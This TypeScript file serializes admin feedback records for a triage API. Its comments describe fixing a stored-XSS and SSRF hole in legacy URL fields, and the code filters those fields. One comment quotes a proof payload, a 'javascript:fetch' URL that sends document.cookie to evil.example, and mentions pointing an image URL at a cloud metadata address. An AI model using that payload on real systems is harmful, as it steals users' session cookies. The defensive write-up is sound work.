import type { discoveryRepo } from "../../data/index.ts";
import type { AdminFeedback } from "../../schemas/admin.ts";
import type { UserSummary } from "../../schemas/user.ts";
import { mediaUrlV1 } from "../media/sign-url.ts";
import { isSafeKey, keyForUrl, urlForKey } from "../uploads/store.ts";
import { userSummary } from "../users/serialize.ts";
import { fixReplyDraft } from "./linear-sync.ts";
import {
  canCreateLinearIssue,
  canLinkLinearIssue,
  canReplyToFeedback,
  canSetFeedbackStatus,
  canTranscribeFeedback,
  type FeedbackIntegrations,
} from "./capabilities.ts";

/**
 * THE `AdminFeedback` REPRESENTATION — §2.13 #126, tier `internal`
 *
 * WHY THIS MOVED OUT OF `modules/discovery/serialize.ts`. It was there while
 * triage was two operations (a list and a status transition) and the domain's
 * only outbound dependency was none. It is here now because the four
 * integrations are real: the `can` block is computed from
 * `modules/feedback/capabilities.ts`, whose predicates the ROUTES enforce, and
 * a serializer that lives one directory away from the predicates it publishes
 * is a serializer that drifts from them. Search hits, broadcasts and the
 * dashboard stay where they are; nothing else read this function.
 *
 * THE MEDIA URLS ARE `/api/v1/media/…`, AND THEY WERE NOT
 * `voiceUrl` and `imageUrls` were built with the legacy `mediaUrl()`, so an
 * `/api/v1` response carried `/theta/media/<id>` — a prefix §4.1 Step 4
 * DELETES. An /api/v1 representation whose URLs die when the legacy surface
 * does is not a contract; it is a countdown. `http/serialize.ts` made exactly
 * this argument for `avatarObject()` and the fix was applied only there.
 *
 * THE TIER IS AN ARGUMENT, NOT A LOOKUP, and for this resource that matters
 * more than for most. A feedback voice memo is the archetype of an upload
 * whose reference is NOT a group: `referencedAndVisible` (src/data/media.ts)
 * enumerates avatars, post attachments, covers, emojis, events, documents and
 * DM attachments, and `feedbacks.voice_upload_id` is in NONE of them. So every
 * feedback attachment resolves to PROTECTED tier and gets a signed URL — which
 * is the correct answer, and one nothing but `publicTierSet` could have
 * produced. Deriving it from anything the caller happens to know would be a
 * second statement of a rule `src/data/media.ts` exists to state once, and it
 * would have guessed "public" for a private screenshot.
 *
 * `full`, never a rendition: a screenshot in a triage queue is opened to be
 * read, and a voice memo has no thumbnail at all.
 *
 * THE LEGACY TEXT COLUMNS ARE THE FALLBACK, AND THEY ARE UNTRUSTED INPUT
 * An earlier version of this paragraph said `feedbacks.voice_url` /
 * `image_urls` "are `/uploads/<sha1>.<ext>` storage paths on every row". THAT
 * WAS FALSE AND NOTHING ENFORCED IT. Those two columns are written by the
 * still-live `POST /theta/feedback`, which accepts any `z.string()` from any
 * signed-in member — so a member chooses the bytes of a field this schema
 * documents as "A media URL" and a platform admin's triage screen renders as
 * `<img src>` and `<a href>`. It was proved with
 * `voice_url: "javascript:fetch('https://evil.example/'+document.cookie)"`
 * and an `image_urls` entry pointing at `169.254.169.254`: both came back
 * verbatim from `GET /api/v1/admin/feedbacks` (review batch 6, finding 3).
 *
 * THE FIX IS HERE AND NOT AT THE INPUT. The legacy route is deleted whole at
 * §4.1 Step 4 and the rows it wrote outlive it, so validating on the way in
 * would fix neither the existing rows nor this representation. What ships is
 * this serializer, and the rule it now keeps is:
 *
 *   EMIT A URL THIS SERVICE BUILT, OR EMIT NOTHING.
 *
 * `storagePath()` below re-derives the value from a key it has checked, so
 * the string on the wire is composed here rather than copied from the column;
 * anything that does not reduce to a key this store could have written is
 * `null` for the voice memo and DROPPED from `imageUrls`. A pre-0019 row that
 * really does carry `/uploads/default/original/1X/<sha1>.<ext>` is unaffected
 * and stays openable — `GET /uploads/*` survives Step 4 (§2.14 argues it at
 * length). A row that HAS an upload reference never reaches any of this: the
 * reference always wins and produces a signed `/api/v1/media/…`.
 *
 * WHAT IS DELIBERATELY NOT DONE: no attempt to "repair" an absolute
 * `https://…/uploads/…` that an older client sent. Guessing which host a
 * string meant is how a validator becomes a redirector; a triage screen that
 * shows nothing for one migrated attachment is recoverable, and the row's
 * `message` still says what the submission was about.
 */

/**
 * A stored value -> a storage path this service composed, or `null`.
 *
 * Two conditions, both necessary: it addresses THIS service's upload store
 * (`/uploads/…`, so no scheme, no host, no `javascript:`), and the key it
 * reduces to is one the store could have written (`isSafeKey` — no traversal,
 * no absolute path, no NUL). The return value is rebuilt with `urlForKey`
 * from the validated key, so no byte of the caller's string survives except
 * the key itself.
 */
function storagePath(stored: string | null | undefined): string | null {
  if (!stored) return null;
  const key = keyForUrl(stored);
  if (!key || !isSafeKey(key)) return null;
  return urlForKey(key);
}
export function serializeAdminFeedback(input: {
  row: discoveryRepo.FeedbackV1Row;
  /** Built by `usersRepo.userSummariesByIds` — THE batched identity reader. */
  repliedBy: UserSummary | null;
  /** The row's reply log, oldest first, each with its admin resolved. */
  replies: readonly {
    reply: discoveryRepo.FeedbackReplyRow;
    repliedBy: UserSummary | null;
  }[];
  /**
   * `users.admin` (ruling O-20), decided by the ROUTE before it looked the row
   * up. Passed in rather than re-derived: the caller's capability is settled
   * before the target's state is read, or the 403/404 split becomes an
   * enumeration oracle (§0.2).
   */
  isSiteAdmin: boolean;
  /** From `feedbackIntegrations()`. One read for a whole page. */
  integrations: FeedbackIntegrations;
  /** From `publicTierSet` — ONE batched statement for the whole page. */
  publicUploadIds: ReadonlySet<number>;
}): AdminFeedback {
  const { row, integrations, publicUploadIds } = input;

  const url = (uploadId: number): string =>
    mediaUrlV1(uploadId, "full", publicUploadIds.has(uploadId));

  /**
   * The reference wins whenever there is one; the legacy strings are filtered
   * rather than trusted, and an entry that does not survive is DROPPED. A
   * shorter array is the honest answer — the alternative is a `null` hole in
   * a list whose only meaning is "the attachments, in order".
   */
  const imageUrls =
    row.imageUploadIds.length > 0
      ? row.imageUploadIds.map(url)
      : row.imageUrls
          .map(storagePath)
          .filter((path): path is string => path != null);

  return {
    id: row.id,
    submittedBy:
      row.userId == null
        ? null
        : userSummary({
            id: row.userId,
            name: row.userName,
            avatarUploadId: row.userAvatarUploadId,
            // A bot never submits feedback in v1.
            isBot: false,
            nameVerified: row.userNameVerified ?? false,
          }),
    submittedByEmail: row.userEmail,
    message: row.message,
    voiceUrl:
      row.voiceUploadId != null
        ? url(row.voiceUploadId)
        : storagePath(row.voiceUrl),
    imageUrls,
    transcript: row.transcript,
    transcribedAt: row.transcribedAt?.toISOString() ?? null,
    clientInfo: row.clientInfo,
    status: row.status,
    linearIssueIdentifier: row.linearIssueIdentifier,
    linearIssueUrl: row.linearIssueUrl,
    repliedBy: input.repliedBy,
    replySubject: row.replySubject,
    replyBody: row.replyBody,
    repliedAt: row.repliedAt?.toISOString() ?? null,
    replies: input.replies.map(({ reply, repliedBy }) => ({
      id: reply.id,
      subject: reply.subject,
      body: reply.body,
      repliedBy,
      sentAt: reply.createdAt.toISOString(),
      postedToLinear: reply.linearCommentId != null,
    })),
    fixedAt: row.fixedAt?.toISOString() ?? null,
    awaitingFixReply: row.awaitingFixReply,
    fixReplyDraft: row.awaitingFixReply ? fixReplyDraft(row.userLocale) : null,
    createdAt: row.createdAt.toISOString(),
    can: {
      setStatus: canSetFeedbackStatus(input.isSiteAdmin),
      createLinearIssue: canCreateLinearIssue(input.isSiteAdmin, integrations),
      transcribe: canTranscribeFeedback(input.isSiteAdmin, row, integrations),
      reply: canReplyToFeedback(input.isSiteAdmin, row, integrations),
      linkLinearIssue: canLinkLinearIssue(input.isSiteAdmin, row, integrations),
    },
  };
}

/** Every upload id one page of rows can produce a URL for. */
export function feedbackUploadIds(
  rows: readonly discoveryRepo.FeedbackV1Row[],
): number[] {
  const ids: number[] = [];
  for (const row of rows) {
    if (row.voiceUploadId != null) ids.push(row.voiceUploadId);
    ids.push(...row.imageUploadIds);
  }
  return ids;
}
